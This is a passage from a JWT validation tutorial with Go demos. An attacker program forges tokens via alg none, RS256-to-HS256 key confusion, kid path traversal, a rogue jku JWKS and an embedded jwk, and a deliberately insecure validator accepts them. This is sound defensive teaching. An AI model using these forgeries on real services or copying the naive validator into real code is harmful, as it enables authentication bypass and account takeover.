#iam-ory #web-security #hydra

# JWT validation and attacks

> [!abstract] What you will learn
> - The complete checklist a receiver must run on every JWT, in order: structure, type, algorithm, key, signature, then `iss`, `aud`, `exp`, `nbf`, `iat`, `sub`, `jti`.
> - The classic attacks, each one a validator that let the token decide how to check it: `alg: none`, RS256-to-HS256 key confusion, `kid` injection, and `jku`, `x5u` and embedded `jwk` abuse.
> - Token substitution: an ID token or a token for another API accepted where an access token for *this* API was expected, and how explicit typing and audience checks stop it.
> - A demo that runs fourteen tokens through a naive validator and a correct one, plus real Hydra tokens through three validator policies.
> - Why a JWT cannot be revoked by itself, demonstrated against Hydra's revocation endpoint.
> - What Hydra and Oathkeeper v26.2.0 do and do not check, and the configuration that closes the gaps.

## The problem

[[11 - JWT Anatomy]] ended with a warning: the signature only protects anything if every receiver verifies it, with the right key and the right algorithm, and then checks the claims. The receiver is in a strange position. The token arrives from the client, who may be the attacker, and its header *describes how to verify it*: which algorithm (`alg`), which key (`kid`), even where to download keys (`jku`) or the key itself (`jwk`). Every classic JWT attack is the same mistake: the validator believed the token about how to check the token.

RFC 8725, the JWT Best Current Practices, describes the root of the best-known two: "The algorithm can be changed to "none" by an attacker, and some libraries would trust this value and "validate" the JWT without checking any signature", and "An "RS256" (RSA, 2048 bit) parameter value can be changed into "HS256" (HMAC, SHA-256), and some libraries would try to validate the signature using HMAC-SHA256 and using the RSA public key as the HMAC shared secret" ([RFC 8725 §2.1](https://www.rfc-editor.org/rfc/rfc8725#section-2.1)).

The rule that fixes all of them: **the receiver decides, from its own configuration, which issuer, which algorithms, which keys, which audience and which token type it accepts. The token can only select among things the receiver already trusts.**

## The validation checklist

Run these in order, and reject on the first failure. The first group runs before you trust a single claim.

| # | Check | Rule | Source |
|---|---|---|---|
| 1 | Structure | Exactly three base64url parts (or five for an encrypted JWT, a JWE, handled separately); header and payload are JSON objects | RFC 7519 §7.2 |
| 2 | Type (`typ`) | Matches the kind of token you expect, for example `at+jwt` for access tokens | RFC 9068 §4; RFC 8725 §3.11 |
| 3 | Algorithm (`alg`) | In *your* allow-list, never `none`, and matching the key's own algorithm | RFC 8725 §3.1 |
| 4 | Key (`kid`) | Looked up only in the issuer's key set you obtained yourself (configuration or the issuer's metadata), never from `jku`, `x5u` or `jwk` in the token | RFC 8725 §3.8, §3.10 |
| 5 | Signature | Verified over the received segments | RFC 7515 |
| 6 | `iss` | Exactly equals the expected issuer, and the key belongs to that issuer | RFC 8725 §3.8; RFC 9068 §4 |
| 7 | `aud` | Contains your own identifier | RFC 8725 §3.9; RFC 9068 §4 |
| 8 | `exp` | Present and in the future (small leeway) | RFC 7519 §4.1.4; RFC 9068 §4 |
| 9 | `nbf` | If present, in the past (small leeway) | RFC 7519 §4.1.5 |
| 10 | `iat` | If present, not in the future; optionally not too old | RFC 7519 §4.1.6 |
| 11 | `sub` | Present and a valid subject for this issuer | RFC 8725 §3.8 |
| 12 | `jti` | If you keep a deny-list or replay cache, not in it | RFC 7519 §4.1.7 |
| 13 | Authorization | Scopes, roles or other claims allow *this* request | RFC 9068 §4 |

RFC 8725 is precise about the algorithm check: "Libraries MUST enable the caller to specify a supported set of algorithms and MUST NOT use any other algorithms when performing cryptographic operations. The library MUST ensure that the "alg" or "enc" header specifies the same algorithm that is used for the cryptographic operation. Moreover, each key MUST be used with exactly one algorithm, and this MUST be checked when the cryptographic operation is performed" (§3.1).

On clock skew, RFC 7519 says implementers "MAY provide for some small leeway, usually no more than a few minutes" for `exp` and `nbf`. Thirty to sixty seconds is a common choice; longer leeway extends every token's life.

RFC 9068 §4 condenses the access-token version: the resource server "MUST verify that the "typ" header value is "at+jwt" or "application/at+jwt""; the issuer "MUST exactly match the value of the "iss" claim"; it "MUST validate that the "aud" claim contains a resource indicator value corresponding to an identifier the resource server expects for itself"; it "MUST reject any JWT in which the value of "alg" is "none"" and "MUST use the keys provided by the authorization server"; and "The current time MUST be before the time represented by the "exp" claim."

## The attacks

**`alg: none`.** RFC 7519 defines "unsecured JWTs" with `alg: none` and an empty signature. A validator that reads `alg` from the header and dispatches on it will happily "verify" a token with no signature at all. The draft revision of RFC 8725 adds a twist seen in real libraries: some kept a deny-list containing `none` but compared case-insensitively while parsing, so "an attacker could change the "alg" value to "noNE" and bypass the security check" ([draft-ietf-oauth-rfc8725bis-10 §2.11](https://datatracker.ietf.org/doc/draft-ietf-oauth-rfc8725bis/)). Allow-lists, not deny-lists.

**Key confusion (RS256 to HS256).** The issuer signs with an RSA private key; the validator holds the RSA *public* key. Mallory takes that public key (it is public: it is in the issuer's JSON Web Key Set, the JWKS), uses its bytes as an HMAC (keyed-hash) secret, signs a forged token with `alg: HS256`, and sends it. A validator that picks the algorithm from the header and passes "the key" to whatever algorithm it chose ends up computing an HMAC with the public key, which matches. The fix is RFC 8725's "each key MUST be used with exactly one algorithm".

**`kid` injection.** `kid` is a lookup key, and lookups have injection bugs. A validator that builds a file path (`keys/<kid>`), a SQL query or an LDAP filter from `kid` can be pointed somewhere the attacker controls or can predict. The demo uses a `kid` of `../../…/dev/null` (twelve `../` steps): the naive validator reads an empty file and uses it as an HMAC secret, so Mallory signs with an empty key. RFC 8725 §3.10: "Applications should ensure that this does not create SQL or LDAP injection vulnerabilities by validating and/or sanitizing the received value"; the draft revision strengthens "should" to "MUST".

**`jku`, `x5u` and embedded `jwk`.** These header parameters let a token say where its key is (`jku`: a JWK Set URL; `x5u`: an X.509 certificate URL) or carry the key itself (`jwk`). A validator that follows them verifies the token against a key Mallory chose. Following a URL from a token is also a server-side request forgery (SSRF) vector, where Mallory makes your server send requests to internal addresses: "blindly following a "jku" (JWK set URL) or "x5u" (X.509 URL) header, which may contain an arbitrary URL, could result in server-side request forgery (SSRF) attacks. Applications SHOULD protect against such attacks, e.g., by matching the URL to a whitelist of allowed locations and ensuring no cookies are sent in the GET request" (RFC 8725 §3.10). The draft revision adds that without an allow-list the server "MUST check what a hostname resolves to and avoid making a request if it resolves to a loopback or local IP address".

**Substitution and cross-JWT confusion.** A perfectly valid, correctly signed token used in the wrong place: an ID token presented as an access token, a token for `billing.example.com` presented to `api.example.com`. RFC 8725 §2.8: "it becomes increasingly important to prevent cases of JWT tokens that have been issued for one purpose being subverted and used for another". The defences are explicit typing (`typ`), audience checks, and, per the draft revision §3.12, validation rules for different kinds of JWT that are "mutually exclusive, rejecting JWTs of the wrong kind": different `typ`, different required claims, or different keys.

**Missing claims.** RFC 7519 makes no claim mandatory. A library that checks `exp` only *when present* accepts a token without one forever. Your validator must *require* `exp` (and `iss`, `aud`, `sub`), not just check them if they exist.

## Seeing it: fourteen tokens, two validators

The demo has three Go programs:

- `issuer`: a toy authorization server on `127.0.0.1:9550` that signs RS256 tokens with `kid: k1`, publishes its JWKS, writes its public key to `keys/k1`, and on request issues tokens with particular defects (expired, no `exp`, future `nbf`, a clock 20 seconds ahead, the wrong audience, an ID token, a revoked `jti`).
- `attacker`: Mallory. It downloads the issuer's public key from the JWKS, forges tokens claiming `sub: ravi` and `scope: admin` with each header attack, and serves her own JWKS on `127.0.0.1:9551` for the `jku` attack.
- `validate`: runs every token through two validators. The **naive** one does what the header says: dispatches on `alg`, reads `keys/<kid>` from disk, follows `jku`, uses an embedded `jwk`, and checks `exp` only if present. The **correct** one uses `github.com/golang-jwt/jwt/v5` with an algorithm allow-list of `RS256`, the expected issuer and audience, `exp` required, `iat` checked, 30 seconds of leeway, keys only from the issuer's JWKS fetched at startup and matched by `kid`, a key-to-algorithm check, a `typ: at+jwt` check, a required `sub`, and a `jti` deny-list.

`issuer/main.go`:

```go
package main

import (
	"crypto/rand"
	"crypto/rsa"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"log"
	"math/big"
	"net/http"
	"os"
	"time"

	"github.com/golang-jwt/jwt/v5"
)

const issuer = "https://auth.example.com"

var key, _ = rsa.GenerateKey(rand.Reader, 2048)
var revoked = []string{}

func b64(b []byte) string { return base64.RawURLEncoding.EncodeToString(b) }

func issue(kind string) string {
	now := time.Now()
	typ, aud := "at+jwt", "https://api.example.com"
	c := jwt.MapClaims{"iss": issuer, "sub": "mallory", "scope": "read",
		"iat": now.Unix(), "nbf": now.Unix(), "exp": now.Add(5 * time.Minute).Unix()}
	switch kind {
	case "id":
		typ, aud = "JWT", "app"
	case "billing":
		aud = "https://billing.example.com"
	case "expired":
		c["iat"], c["nbf"], c["exp"] = now.Add(-10*time.Minute).Unix(), now.Add(-10*time.Minute).Unix(), now.Add(-5*time.Minute).Unix()
	case "noexp":
		delete(c, "exp")
	case "future":
		c["iat"], c["nbf"] = now.Unix(), now.Add(10*time.Minute).Unix()
	case "skew":
		c["iat"], c["nbf"] = now.Add(20*time.Second).Unix(), now.Add(20*time.Second).Unix()
	}
	jti := make([]byte, 16)
	rand.Read(jti)
	c["aud"], c["jti"] = aud, b64(jti)
	if kind == "revoked" {
		revoked = append(revoked, c["jti"].(string))
	}
	t := jwt.NewWithClaims(jwt.SigningMethodRS256, c)
	t.Header["kid"], t.Header["typ"] = "k1", typ
	s, err := t.SignedString(key)
	if err != nil {
		log.Fatal(err)
	}
	return s
}

func main() {
	der, _ := x509.MarshalPKIXPublicKey(&key.PublicKey)
	os.MkdirAll("keys", 0o755)
	os.WriteFile("keys/k1", pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: der}), 0o644)

	http.HandleFunc("GET /jwks.json", func(w http.ResponseWriter, r *http.Request) {
		json.NewEncoder(w).Encode(map[string]any{"keys": []map[string]string{{
			"kty": "RSA", "use": "sig", "alg": "RS256", "kid": "k1",
			"n": b64(key.N.Bytes()), "e": b64(big.NewInt(int64(key.E)).Bytes())}}})
	})
	http.HandleFunc("GET /token", func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte(issue(r.URL.Query().Get("kind"))))
	})
	http.HandleFunc("GET /revoked", func(w http.ResponseWriter, r *http.Request) {
		json.NewEncoder(w).Encode(revoked)
	})
	log.Fatal(http.ListenAndServe("127.0.0.1:9550", nil))
}
```

`attacker/main.go`:

```go
package main

import (
	"crypto"
	"crypto/hmac"
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"io"
	"log"
	"math/big"
	"net/http"
	"os"
	"strings"
	"time"
)

const as = "http://127.0.0.1:9550"

var enc = base64.RawURLEncoding

func get(path string) string {
	resp, err := http.Get(as + path)
	if err != nil {
		log.Fatal(err)
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	return string(b)
}

func seg(v any) string { b, _ := json.Marshal(v); return enc.EncodeToString(b) }

func hs256(key []byte, input string) string {
	m := hmac.New(sha256.New, key)
	m.Write([]byte(input))
	return enc.EncodeToString(m.Sum(nil))
}

func rs256(k *rsa.PrivateKey, input string) string {
	h := sha256.Sum256([]byte(input))
	s, _ := rsa.SignPKCS1v15(rand.Reader, k, crypto.SHA256, h[:])
	return enc.EncodeToString(s)
}

func jwk(pub *rsa.PublicKey, kid string) map[string]string {
	return map[string]string{"kty": "RSA", "kid": kid, "alg": "RS256",
		"n": enc.EncodeToString(pub.N.Bytes()), "e": enc.EncodeToString(big.NewInt(int64(pub.E)).Bytes())}
}

func main() {
	var set struct{ Keys []struct{ N, E string } }
	json.Unmarshal([]byte(get("/jwks.json")), &set)
	n, _ := enc.DecodeString(set.Keys[0].N)
	e, _ := enc.DecodeString(set.Keys[0].E)
	victimPub := &rsa.PublicKey{N: new(big.Int).SetBytes(n), E: int(new(big.Int).SetBytes(e).Int64())}
	der, _ := x509.MarshalPKIXPublicKey(victimPub)
	victimPEM := pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: der})

	mine, _ := rsa.GenerateKey(rand.Reader, 2048)
	now := time.Now().Unix()
	evil := seg(map[string]any{"iss": "https://auth.example.com", "sub": "ravi", "scope": "admin",
		"aud": "https://api.example.com", "iat": now, "nbf": now, "exp": now + 300, "jti": "forged"})

	legit := get("/token?kind=access")
	p := strings.Split(legit, ".")
	forge := func(h map[string]any, sign func(string) string) string {
		in := seg(h) + "." + evil
		return in + "." + sign(in)
	}
	tokens := [][2]string{
		{"legitimate access token", legit},
		{"tampered payload, original signature", p[0] + "." + evil + "." + p[2]},
		{"alg: none", forge(map[string]any{"alg": "none", "typ": "at+jwt"}, func(string) string { return "" })},
		{"RS256 -> HS256 key confusion", forge(map[string]any{"alg": "HS256", "typ": "at+jwt", "kid": "k1"},
			func(in string) string { return hs256(victimPEM, in) })},
		{"kid path traversal to /dev/null", forge(map[string]any{"alg": "HS256", "typ": "at+jwt", "kid": "../../../../../../../../../../../../dev/null"},
			func(in string) string { return hs256(nil, in) })},
		{"jku points to attacker JWKS", forge(map[string]any{"alg": "RS256", "typ": "at+jwt", "kid": "k1", "jku": "http://127.0.0.1:9551/jwks.json"},
			func(in string) string { return rs256(mine, in) })},
		{"embedded jwk header", forge(map[string]any{"alg": "RS256", "typ": "at+jwt", "kid": "k1", "jwk": jwk(&mine.PublicKey, "k1")},
			func(in string) string { return rs256(mine, in) })},
		{"expired 5 minutes ago", get("/token?kind=expired")},
		{"no exp claim", get("/token?kind=noexp")},
		{"nbf 10 minutes in the future", get("/token?kind=future")},
		{"issuer clock 20 s ahead", get("/token?kind=skew")},
		{"token for another API (aud)", get("/token?kind=billing")},
		{"ID token used as access token", get("/token?kind=id")},
		{"revoked jti", get("/token?kind=revoked")},
	}
	for _, t := range tokens[2:7] {
		h, _ := enc.DecodeString(strings.Split(t[1], ".")[0])
		log.Printf("%-32s header=%s", t[0], h)
	}
	f, _ := os.Create("tokens.json")
	json.NewEncoder(f).Encode(tokens)
	f.Close()

	http.HandleFunc("/jwks.json", func(w http.ResponseWriter, r *http.Request) {
		log.Printf("attacker JWKS fetched by %s", r.UserAgent())
		json.NewEncoder(w).Encode(map[string]any{"keys": []any{jwk(&mine.PublicKey, "k1")}})
	})
	log.Fatal(http.ListenAndServe("127.0.0.1:9551", nil))
}
```

`validate/main.go`:

```go
package main

import (
	"crypto"
	"crypto/hmac"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"errors"
	"fmt"
	"math/big"
	"net/http"
	"os"
	"slices"
	"strings"
	"time"

	"github.com/golang-jwt/jwt/v5"
)

var enc = base64.RawURLEncoding

type jwkKey struct{ Kty, Kid, Alg, N, E string }

func rsaFromJWK(k jwkKey) *rsa.PublicKey {
	n, _ := enc.DecodeString(k.N)
	e, _ := enc.DecodeString(k.E)
	return &rsa.PublicKey{N: new(big.Int).SetBytes(n), E: int(new(big.Int).SetBytes(e).Int64())}
}

func fetchJSON(url string, v any) error {
	resp, err := http.Get(url)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	return json.NewDecoder(resp.Body).Decode(v)
}

// naive trusts the token to say how it should be verified.
func naive(tok string) error {
	p := strings.Split(tok, ".")
	if len(p) != 3 {
		return errors.New("malformed")
	}
	var h struct {
		Alg, Kid, Jku string
		Jwk           *jwkKey
	}
	hb, _ := enc.DecodeString(p[0])
	json.Unmarshal(hb, &h)
	sig, _ := enc.DecodeString(p[2])
	digest := sha256.Sum256([]byte(p[0] + "." + p[1]))

	var c struct{ Exp int64 }
	cb, _ := enc.DecodeString(p[1])
	json.Unmarshal(cb, &c)
	if c.Exp != 0 && time.Now().Unix() > c.Exp {
		return errors.New("expired")
	}
	if h.Alg == "none" {
		return nil
	}

	var pub *rsa.PublicKey
	var secret []byte
	switch {
	case h.Jku != "":
		var set struct{ Keys []jwkKey }
		if err := fetchJSON(h.Jku, &set); err != nil {
			return err
		}
		for _, k := range set.Keys {
			if k.Kid == h.Kid {
				pub = rsaFromJWK(k)
			}
		}
	case h.Jwk != nil:
		pub = rsaFromJWK(*h.Jwk)
	default:
		b, err := os.ReadFile("keys/" + h.Kid)
		if err != nil {
			return err
		}
		secret = b
		if blk, _ := pem.Decode(b); blk != nil {
			k, _ := x509.ParsePKIXPublicKey(blk.Bytes)
			pub, _ = k.(*rsa.PublicKey)
		}
	}

	switch h.Alg {
	case "HS256":
		m := hmac.New(sha256.New, secret)
		m.Write([]byte(p[0] + "." + p[1]))
		if !hmac.Equal(sig, m.Sum(nil)) {
			return errors.New("bad HMAC")
		}
	case "RS256":
		if pub == nil || rsa.VerifyPKCS1v15(pub, crypto.SHA256, digest[:], sig) != nil {
			return errors.New("bad RSA signature")
		}
	default:
		return errors.New("unknown alg")
	}
	return nil
}

type correct struct {
	keys    map[string]jwkKey
	revoked []string
	parser  *jwt.Parser
}

func newCorrect(jwksURI, revokedURI string) (*correct, error) {
	var set struct{ Keys []jwkKey }
	if err := fetchJSON(jwksURI, &set); err != nil {
		return nil, err
	}
	v := &correct{keys: map[string]jwkKey{}}
	for _, k := range set.Keys {
		v.keys[k.Kid] = k
	}
	if err := fetchJSON(revokedURI, &v.revoked); err != nil {
		return nil, err
	}
	v.parser = jwt.NewParser(
		jwt.WithValidMethods([]string{"RS256"}),
		jwt.WithIssuer("https://auth.example.com"),
		jwt.WithAudience("https://api.example.com"),
		jwt.WithExpirationRequired(),
		jwt.WithIssuedAt(),
		jwt.WithLeeway(30*time.Second),
	)
	return v, nil
}

func (v *correct) validate(tok string) error {
	t, err := v.parser.Parse(tok, func(t *jwt.Token) (any, error) {
		if typ, _ := t.Header["typ"].(string); typ != "at+jwt" && typ != "application/at+jwt" {
			return nil, fmt.Errorf("typ %q is not at+jwt", typ)
		}
		kid, _ := t.Header["kid"].(string)
		k, ok := v.keys[kid]
		if !ok {
			return nil, fmt.Errorf("unknown kid %q", kid)
		}
		if k.Kty != "RSA" || k.Alg != t.Method.Alg() {
			return nil, fmt.Errorf("key %q is not for %s", kid, t.Method.Alg())
		}
		return rsaFromJWK(k), nil
	})
	if err != nil {
		return err
	}
	c := t.Claims.(jwt.MapClaims)
	if sub, _ := c.GetSubject(); sub == "" {
		return errors.New("missing sub")
	}
	if jti, _ := c["jti"].(string); jti == "" || slices.Contains(v.revoked, jti) {
		return fmt.Errorf("jti %q missing or revoked", jti)
	}
	return nil
}

func verdict(err error) string {
	if err == nil {
		return "ACCEPT"
	}
	return "reject: " + err.Error()
}

func main() {
	good, err := newCorrect("http://127.0.0.1:9550/jwks.json", "http://127.0.0.1:9550/revoked")
	if err != nil {
		panic(err)
	}
	var tokens [][2]string
	b, _ := os.ReadFile("tokens.json")
	json.Unmarshal(b, &tokens)
	for _, t := range tokens {
		fmt.Printf("| %s | %s | %s |\n", t[0], verdict(naive(t[1])), verdict(good.validate(t[1])))
	}
}
```

> [!warning] Toy code
> The naive validator is deliberately broken; never copy it. The issuer's revocation list is an unauthenticated endpoint. Only run attack demos like this against your own local servers.

`run.sh`:

```bash
#!/usr/bin/env bash
set -u
cd "$(dirname "$0")"
GOPROXY=off go build -o bin/ ./issuer ./attacker ./validate || exit 1
rm -rf keys tokens.json
./bin/issuer & ISS=$!
sleep 1
./bin/attacker 2> attacker.log & ATT=$!
sleep 2
echo "| Token | Naive validator | Correct validator |"
echo "|---|---|---|"
./bin/validate
sleep 0.5
kill $ISS $ATT; wait 2>/dev/null
echo; echo "== attacker log"; cut -c21- attacker.log | cut -c1-200
```

Output (Go 1.27.4, `github.com/golang-jwt/jwt/v5` v5.3.1, captured 2026-11-29; two consecutive runs produced identical results apart from random identifiers):

```text
| Token | Naive validator | Correct validator |
|---|---|---|
| legitimate access token | ACCEPT | ACCEPT |
| tampered payload, original signature | reject: bad RSA signature | reject: token signature is invalid: crypto/rsa: verification error |
| alg: none | ACCEPT | reject: token signature is invalid: signing method none is invalid |
| RS256 -> HS256 key confusion | ACCEPT | reject: token signature is invalid: signing method HS256 is invalid |
| kid path traversal to /dev/null | ACCEPT | reject: token signature is invalid: signing method HS256 is invalid |
| jku points to attacker JWKS | ACCEPT | reject: token signature is invalid: crypto/rsa: verification error |
| embedded jwk header | ACCEPT | reject: token signature is invalid: crypto/rsa: verification error |
| expired 5 minutes ago | reject: expired | reject: token has invalid claims: token is expired |
| no exp claim | ACCEPT | reject: token has invalid claims: token is missing required claim: exp claim is required |
| nbf 10 minutes in the future | ACCEPT | reject: token has invalid claims: token is not valid yet |
| issuer clock 20 s ahead | ACCEPT | ACCEPT |
| token for another API (aud) | ACCEPT | reject: token has invalid claims: token has invalid audience |
| ID token used as access token | ACCEPT | reject: token is unverifiable: error while executing keyfunc: typ "JWT" is not at+jwt |
| revoked jti | ACCEPT | reject: jti "KNrGE726Q8nBbCCRPtmbWg" missing or revoked |

== attacker log
alg: none                        header={"alg":"none","typ":"at+jwt"}
RS256 -> HS256 key confusion     header={"alg":"HS256","kid":"k1","typ":"at+jwt"}
kid path traversal to /dev/null  header={"alg":"HS256","kid":"../../../../../../../../../../../../dev/null","typ":"at+jwt"}
jku points to attacker JWKS      header={"alg":"RS256","jku":"http://127.0.0.1:9551/jwks.json","kid":"k1","typ":"at+jwt"}
embedded jwk header              header={"alg":"RS256","jwk":{"alg":"RS256","e":"AQAB","kid":"k1","kty":"RSA","n":"q1pcRvVnGRJr9NEVBVuZ4zd67P8KnSDdAxhXGdBEOzyvYoVJzZVmOIIDLY4FCHIa0fJ0ZZd_-5hw2-YGuIQX-
attacker JWKS fetched by Go-http-client/1.1
```

### Reading the output

- **Tampered payload:** both validators rejected it. Even the naive one computes *a* signature check when the header is honest. Every other forgery works by changing the header.
- **`alg: none`:** the naive validator accepted a token with an empty signature. The correct one rejected it before touching any key, because `none` is not in its allow-list.
- **Key confusion:** the naive validator read `keys/k1`, which holds the RSA public key in PEM form, and because the header said `HS256` it used those bytes as an HMAC secret. Mallory had computed exactly that HMAC. Accepted. The correct validator rejected `HS256` outright.
- **`kid` path traversal:** the naive validator read `/dev/null` and verified an HMAC keyed with nothing. Accepted.
- **`jku`:** the naive validator downloaded Mallory's JWKS (the attacker log shows the request from `Go-http-client/1.1`), found a key with `kid: k1` there, and verified her signature with her own key. That outbound request is also the SSRF primitive. The correct validator used its own copy of the issuer's `k1` and the signature failed.
- **Embedded `jwk`:** the same, without even a network request.
- **Expired / no `exp` / future `nbf`:** the naive validator caught only the expired token, because it checked `exp` when present. Missing `exp` and future `nbf` passed. The correct validator required `exp` and checked `nbf`.
- **Issuer clock 20 seconds ahead:** both accepted, the correct one because of its 30-second leeway. That is the leeway doing its job; a two-minute skew would be rejected.
- **Wrong audience:** a correctly signed token for `billing.example.com` passed the naive validator. The correct one checked `aud`.
- **ID token as access token:** same signature, same issuer, `typ: JWT` and `aud: app`. The correct validator rejected it on `typ`; it would also have failed on `aud`.
- **Revoked `jti`:** only a validator with a deny-list notices. That list is server-side state, which is the subject of the last section.

## What each party trusts

| Party | Must trust | Must never trust |
|---|---|---|
| Resource server | Its configured issuer, the issuer's keys obtained out of band (configuration or discovery over TLS), its own audience identifier, its algorithm allow-list, its clock | `alg`, `kid`, `jku`, `x5u`, `jwk`, `typ` as instructions; any claim before the signature is verified |
| Issuer | That receivers check `aud` and `typ`, so that tokens it issues for one purpose are not accepted for another | That receivers will notice revocation without introspection |
| Client | Nothing; it presents tokens and should treat access tokens as opaque | |

## How it looks in Ory

### Hydra's tokens through three validator policies

The script below runs Hydra v26.2.0 with `strategies.access_token: jwt`, performs a complete authorization code login with PKCE, Proof Key for Code Exchange (accepting login and consent through Hydra's admin API, so no UI is needed), and passes the resulting access token and ID token to a small Go validator with three policies: strict RFC 9068 (requires `typ: at+jwt` and `aud`), Hydra-aware (any `typ`, but requires `aud`), and careless (any `typ`, no `aud` check). All three check signature, algorithm, issuer and `exp`. It then revokes the access token at Hydra and checks it again.

`hydra.yml`:

```yaml
dsn: memory
serve:
  public:
    port: 9552
    host: 127.0.0.1
  admin:
    port: 9553
    host: 127.0.0.1
urls:
  self:
    issuer: http://127.0.0.1:9552/
  login: https://auth.example.com/login
  consent: https://auth.example.com/consent
strategies:
  access_token: jwt
secrets:
  system:
    - this-is-a-demo-secret-of-32-chars
```

`hydracheck/main.go` and `hydracheck/jwk.go`:

```go
package main

import (
	"encoding/json"
	"fmt"
	"net/http"
	"os"
	"time"

	"github.com/golang-jwt/jwt/v5"
)


type policy struct {
	name        string
	strictTyp   bool
	checkAud    bool
	expectedAud string
}

func keyfunc(jwksURL string, strictTyp bool) jwt.Keyfunc {
	var set struct {
		Keys []map[string]any `json:"keys"`
	}
	resp, err := http.Get(jwksURL)
	if err != nil {
		panic(err)
	}
	json.NewDecoder(resp.Body).Decode(&set)
	resp.Body.Close()
	return func(t *jwt.Token) (any, error) {
		if typ, _ := t.Header["typ"].(string); strictTyp && typ != "at+jwt" && typ != "application/at+jwt" {
			return nil, fmt.Errorf("typ %q is not at+jwt", typ)
		}
		kid, _ := t.Header["kid"].(string)
		for _, k := range set.Keys {
			if k["kid"] == kid {
				b, _ := json.Marshal(k)
				return jwt.ParseRSAPublicKeyFromPEM(pemFromJWK(b))
			}
		}
		return nil, fmt.Errorf("unknown kid %q", kid)
	}
}

func main() {
	issuer, jwks, api := os.Args[1], os.Args[2], os.Args[3]
	tokens := [][2]string{{"Hydra JWT access token", os.Args[4]}, {"Hydra ID token", os.Args[5]}}
	policies := []policy{
		{name: "strict RFC 9068 (typ at+jwt, aud)", strictTyp: true, checkAud: true, expectedAud: api},
		{name: "Hydra-aware (any typ, aud)", checkAud: true, expectedAud: api},
		{name: "careless (any typ, no aud check)"},
	}
	for _, p := range policies {
		opts := []jwt.ParserOption{jwt.WithValidMethods([]string{"RS256"}), jwt.WithIssuer(issuer),
			jwt.WithExpirationRequired(), jwt.WithLeeway(30 * time.Second)}
		if p.checkAud {
			opts = append(opts, jwt.WithAudience(p.expectedAud))
		}
		parser := jwt.NewParser(opts...)
		kf := keyfunc(jwks, p.strictTyp)
		for _, t := range tokens {
			_, err := parser.Parse(t[1], kf)
			v := "ACCEPT"
			if err != nil {
				v = "reject: " + err.Error()
			}
			fmt.Printf("| %s | %s | %s |\n", p.name, t[0], v)
		}
	}
}
```

```go
package main

import (
	"crypto/rsa"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"math/big"
)

func pemFromJWK(b []byte) []byte {
	var k struct{ N, E string }
	json.Unmarshal(b, &k)
	n, _ := base64.RawURLEncoding.DecodeString(k.N)
	e, _ := base64.RawURLEncoding.DecodeString(k.E)
	pub := &rsa.PublicKey{N: new(big.Int).SetBytes(n), E: int(new(big.Int).SetBytes(e).Int64())}
	der, _ := x509.MarshalPKIXPublicKey(pub)
	return pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: der})
}
```

`hydra.sh`:

```bash
#!/usr/bin/env bash
set -u
cd "$(dirname "$0")"
PUB=http://127.0.0.1:9552 ADM=http://127.0.0.1:9553 API=https://api.example.com
GOPROXY=off go build -o bin/hydracheck ./hydracheck || exit 1
${ORY_BIN:-../../bin}/hydra serve all --dev -c hydra.yml > hydra.log 2>&1 &
HPID=$!
for i in $(seq 1 40); do curl -sf $PUB/health/ready >/dev/null && break; sleep 0.5; done
j() { python3 -c "import sys,json; print(json.load(sys.stdin)$1)"; }
loc() { curl -s -o /dev/null -D - "$@" | tr -d '\r' | sed -n 's/^[Ll]ocation: //p'; }
qp() { python3 -c 'import sys,urllib.parse as u; print(u.parse_qs(u.urlsplit(sys.argv[1]).query)[sys.argv[2]][0])' "$1" "$2"; }
CLIENT=$(curl -s -X POST $ADM/admin/clients -H 'Content-Type: application/json' -d "{\"grant_types\":[\"authorization_code\"],\"response_types\":[\"code\"],
  \"redirect_uris\":[\"https://app.example.com/callback\"],\"scope\":\"openid\",\"audience\":[\"$API\"],\"token_endpoint_auth_method\":\"client_secret_basic\"}")
ID=$(echo "$CLIENT" | j '["client_id"]'); SECRET=$(echo "$CLIENT" | j '["client_secret"]')
JAR=$(mktemp -p .)
VERIFIER=dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk; CHALLENGE=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM
L=$(loc -c "$JAR" -b "$JAR" "$PUB/oauth2/auth?client_id=$ID&response_type=code&scope=openid&state=state-1234567890&nonce=nonce-1234567890&redirect_uri=https%3A%2F%2Fapp.example.com%2Fcallback&audience=https%3A%2F%2Fapi.example.com&code_challenge=$CHALLENGE&code_challenge_method=S256")
R=$(curl -s -X PUT "$ADM/admin/oauth2/auth/requests/login/accept?login_challenge=$(qp "$L" login_challenge)" -H 'Content-Type: application/json' -d '{"subject":"asha"}' | j '["redirect_to"]')
L=$(loc -c "$JAR" -b "$JAR" "$R")
R=$(curl -s -X PUT "$ADM/admin/oauth2/auth/requests/consent/accept?consent_challenge=$(qp "$L" consent_challenge)" -H 'Content-Type: application/json' \
  -d "{\"grant_scope\":[\"openid\"],\"grant_access_token_audience\":[\"$API\"]}" | j '["redirect_to"]')
L=$(loc -c "$JAR" -b "$JAR" "$R")
TOK=$(curl -s -u "$ID:$SECRET" -d grant_type=authorization_code -d "code=$(qp "$L" code)" -d redirect_uri=https://app.example.com/callback -d code_verifier=$VERIFIER $PUB/oauth2/token)
AT=$(echo "$TOK" | j '["access_token"]'); IDT=$(echo "$TOK" | j '["id_token"]')
hdr() { echo "$1" | cut -d. -f1 | python3 -c 'import sys,base64; s=sys.stdin.read().strip(); print(base64.urlsafe_b64decode(s+"="*(-len(s)%4)).decode())'; }
aud() { echo "$1" | cut -d. -f2 | python3 -c 'import sys,base64,json; s=sys.stdin.read().strip(); print(json.loads(base64.urlsafe_b64decode(s+"="*(-len(s)%4)))["aud"])'; }
echo "== Tokens from one Hydra v26.2.0 login (authorization code + PKCE, strategies.access_token: jwt)"
